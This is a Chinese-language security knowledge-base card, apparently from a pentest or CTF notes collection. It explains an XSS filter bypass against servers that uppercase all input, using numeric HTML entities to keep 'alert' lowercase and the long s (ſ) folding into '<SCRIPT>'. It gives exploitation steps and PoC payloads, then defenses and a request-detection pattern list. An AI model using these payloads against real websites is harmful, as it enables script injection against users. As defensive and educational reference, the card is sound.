---
id: web-generic-xss-uppercase-transform-entity-long-s-bypass
title: 输入统一转大写时的 XSS 绕过：HTML 数字实体保护 JS 关键字，ſ 经 Unicode 大写折叠拼出 <script>
type: scenario
domain: web
path: web/generic/xss
technique: xss-uppercase-transform-entity-unicode-casefold
aliases:
- 大写转换 XSS
- strtoupper XSS 绕过
- HTML 数字实体绕过大小写
- ſ 绕过
- long s XSS
- Unicode 大写折叠
- <ſcript>
tags:
- xss
- filter-bypass
- uppercase
- html-entity
- unicode
- case-folding
- parser
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V773
  verified_at: '2026-11-14T17:43:51+08:00'
  notes: 已对照原文 0x0B（整体大写后用数字实体保护 alert）与 0x0E（ſ 经大写折成 S 拼 <SCRIPT>，原文谓 ſ 的 ascii 与大写均异于 s）核对一致；已修正触发条件中「浏览器支持 Unicode 大小写折叠」的表述为「服务端 Unicode 感知大写转换折叠 ſ→S，浏览器按 ASCII 大小写不敏感解析」。原文 0x0B payload 在文中截断但结论截图为通关，卡内未超出原文断言。dedup 与 Spring AntPathMatcher ſ 卡/登录大小写卡/通用实体绕过卡均不同链。未复现。
---

## 一句话结论

服务端把输入整体转成大写时，大小写敏感的 JS 关键字（`alert`）会变成 `ALERT` 失效，但 HTML 解析器会在属性/文档解析阶段解码数字实体：用 `&#97;&#108;&#101;&#114;&#116;` 拼出 `alert` 即可绕过；若过滤规则还对 `<` 后接 ASCII 字母插入 `_`，可用 Unicode 长 s `ſ`(U+017F) 写 `<ſcript>`——正则不匹配非 ASCII，随后大写转换把 `ſ` 折成 `S`，得到浏览器可执行的 `<SCRIPT>`。

## 原理

- **两层大小写语义不同**：服务端 `strtoupper`/`toUpperCase` 只改变字母字符；HTML 标签名、属性名对大小写不敏感（`<IMG ONERROR>` 仍有效），而 JavaScript 关键字/标识符大小写敏感（`ALERT` 不是 `alert`）。
- **HTML 数字实体在解析阶段解码**：事件属性值中的 `&#97;` 等会在浏览器解析 HTML 时还原为 `a`。因为实体编码发生在服务端大写转换之后（`&#97;` 不含字母，不受影响），最终进入 JS 引擎的是小写的 `alert`。
- **Unicode 大写折叠**：`ſ`（U+017F，long s）的 Unicode 大写映射是 ASCII `S`。若过滤正则按 ASCII 字符类匹配 `<` 后的字母（`ſ` 不匹配），就不会插入 `_`；随后 `.upper()` 把 `ſ` 变成 `S`，`<ſcript` 变成 `<SCRIPT>`，被 HTML 解析器当作 script 标签执行。
- **外部脚本变体**：把 `src` 指向同域/白名单域下已存在的 JS 文件（文件中已有 `alert(1)`），大写不会破坏 HTML 标签与属性，域名也大小写不敏感，可直接加载执行。
- 本质仍是“服务端规范化（大小写/编码）与浏览器/JS 解析语义不一致”。

## 触发条件

- 输入在 HTML/事件属性或标签上下文中反射（或存储）。
- 服务端对输入做统一大写转换，且过滤依赖 ASCII 大小写/字母。
- 浏览器会解码数字实体、按 ASCII 大小写不敏感解析标签名；把 `ſ` 折叠成 `S` 的是服务端那一步大写转换（需为 Unicode 感知实现，如 Python `str.upper`、.NET `ToUpper`、PHP `mb_strtoupper`；字节级 `strtoupper` 不会折叠），折叠后浏览器收到的已是 ASCII `<SCRIPT>`。

## 利用步骤

1. 确认服务端将输入整体转大写（观察回显：`alert` 变 `ALERT`）。
2. 数字实体变体：构造 `<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;1&#41;>`，服务端大写后实体不变，浏览器解码为 `alert(1)` 执行。
3. Unicode 变体：当过滤器拦截 `<` + ASCII 字母并大写时，提交 `<ſcript src="//same-origin/j.js"></script>`；`ſ` 不被正则匹配，大写后变为 `S`，加载执行。
4. 外部脚本变体：`<script src=https://whitelisted-domain/path/j.js></script>`，利用目标域下已有的 JS 文件（内容含恶意逻辑）执行。
5. 根据上下文替换为实际利用代码。

## PoC

```html
<!-- 数字实体保护 JS 关键字（服务端大写后仍生效） -->
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;1&#41;>

<!-- Unicode long s 拼标签名：<ſcript -> <SCRIPT -->
<ſcript src="https://www.example.com/j.js"></script>

<!-- 大写无害的外部脚本加载 -->
<SCRIPT SRC=https://www.example.com/j.js></SCRIPT>
```

原文 0x0B/0x0E 实测：实体编码的 `onerror` 与 `<ſcript>` 均成功弹窗通关。

## 变体与关联

- 变体：数字实体可换十六进制（`&#x61;`）、命名实体；也可只编码关键字中的部分字符。
- 变体：其它 Unicode 大小写折叠/兼容字符（如 Kelvin sign `K`、`ﬀ` 连字）可用于绕过基于 ASCII 的白名单，具体取决于目标转换与浏览器解析。
- 关联：[[web-generic-xss-filter-bypass-encoding-obfuscation]]（实体/大小写/双写通用绕过）、[[web-generic-xss-apos-entity-attribute-js-breakout]]（实体在属性 JS 中解码）、[[web-generic-xss-html-entity-decode-innerhtml-support]]（实体 + innerHTML 解码）。
- 关联：CSP 场景下外部脚本需同源/白名单；可结合 JSONP 端点。

## 检测与防御

- 防御：不要用大小写转换当作过滤手段；按上下文做输出编码（HTML 实体编码、属性引号、JS 字符串转义）。
- 防御：使用成熟的 HTML sanitizer，并在规范化（Unicode NFC/大小写折叠）后再做检查；禁止不可信输入进入事件属性。
- 防御：CSP 限制 inline script 与外部脚本来源，降低实体/外部 JS 变体的可用性。
- 检测：请求中出现 `&#`/`&#x` 实体、`ſ` 等非 ASCII 字母、"script"大小写变体；响应中事件属性含实体编码。
